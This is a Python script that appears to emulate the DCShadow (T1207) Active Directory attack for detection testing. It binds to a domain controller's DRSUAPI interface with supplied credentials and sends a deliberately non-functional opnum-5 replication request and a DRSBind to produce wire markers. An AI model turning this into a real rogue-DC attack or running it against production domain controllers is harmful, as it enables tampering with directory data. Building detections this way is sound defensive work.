#!/usr/bin/env python3
# DCShadow (T1207) reimplementation of the mimikatz lsadump::dcshadow wire markers: a DRSUAPI bind,
# then a raw IDL_DRSReplicaAdd (opnum 5) request that in a real DCShadow forces the legitimate DC to
# pull replicated changes from the rogue DC. impacket 0.12.0 has no DRSReplicaAdd stub, so opnum 5 is
# sent directly with a DRS context handle as the request body; the Samba DC rejects it, but the
# opnum-5 request PDU on the wire is the detection marker (drsuapi.opnum == 5). A DRSBind (opnum 0)
# is also attempted for realism. No real replication source exists, so no data is exfiltrated.
# Upstream: mimikatz lsadump::dcshadow (gentilkiwi/mimikatz, modules/kuhl_m_lsadump_dc.c) and the
# MS-DRSR opnum map (IDL_DRSReplicaAdd = opnum 5).
import sys, logging, struct
from impacket.dcerpc.v5 import transport, drsuapi, epm
from impacket.dcerpc.v5.rpcrt import RPC_C_AUTHN_LEVEL_PKT_PRIVACY, DCERPCException

def main():
    dc_ip, realm, user, pw = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
    sb = epm.hept_map(dc_ip, drsuapi.MSRPC_UUID_DRSUAPI, protocol="ncacn_ip_tcp")
    print("[dcshadow] DRSUAPI endpoint", sb)
    rpc = transport.DCERPCTransportFactory(sb)
    rpc.set_credentials(user, pw, realm, "", "", None)
    dce = rpc.get_dce_rpc()
    dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
    dce.connect()
    dce.bind(drsuapi.MSRPC_UUID_DRSUAPI)
    print("[dcshadow] DRSUAPI bind OK")
    # (1) Raw IDL_DRSReplicaAdd (opnum 5) FIRST, so the marker is emitted even though the Samba DC
    # rejects it. Body: a 20-byte DRS context handle (zeroed) + a V1 version tag; the opnum-5 request
    # PDU (drsuapi.opnum == 5) is the DCShadow replication-push marker.
    handle = b"\x00" * 20
    body = handle + struct.pack("<I", 1)
    try:
        dce.call(5, body)
        dce.recv()
        print("[dcshadow] IDL_DRSReplicaAdd (opnum 5) replied")
    except DCERPCException as e:
        print("[dcshadow] IDL_DRSReplicaAdd (opnum 5) request sent; server rejected:", repr(e))
    except Exception as e:
        print("[dcshadow] IDL_DRSReplicaAdd (opnum 5) request sent; transport note:", repr(e))
    # (2) DRSBind (opnum 0) for realism; reconnect in case the fault tore the association down.
    try:
        dce2 = rpc.get_dce_rpc(); dce2.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
        dce2.connect(); dce2.bind(drsuapi.MSRPC_UUID_DRSUAPI)
        req = drsuapi.DRSBind()
        req["puuidClientDsa"] = drsuapi.NTDSAPI_CLIENT_GUID
        drs = drsuapi.DRS_EXTENSIONS_INT()
        drs["cb"] = len(drs)
        drs["dwFlags"] = (drsuapi.DRS_EXT_GETCHGREQ_V6 | drsuapi.DRS_EXT_GETCHGREPLY_V6 |
                          drsuapi.DRS_EXT_GETCHGREQ_V8 | drsuapi.DRS_EXT_STRONG_ENCRYPTION)
        drs["SiteObjGuid"] = drsuapi.NULLGUID
        drs["Pid"] = 0; drs["dwReplEpoch"] = 0; drs["dwFlagsExt"] = 0
        drs["ConfigObjGUID"] = drsuapi.NULLGUID; drs["dwExtCaps"] = 0xffffffff
        req["pextClient"]["cb"] = len(drs)
        req["pextClient"]["rgb"] = list(drs.getData())
        dce2.request(req)
        print("[dcshadow] DRSBind (opnum 0) OK")
    except Exception as e:
        print("[dcshadow] DRSBind (opnum 0) attempt:", repr(e))

if __name__ == "__main__":
    logging.disable(logging.CRITICAL)
    try:
        main()
    except Exception as e:
        print("[dcshadow] error:", repr(e)); sys.exit(0)
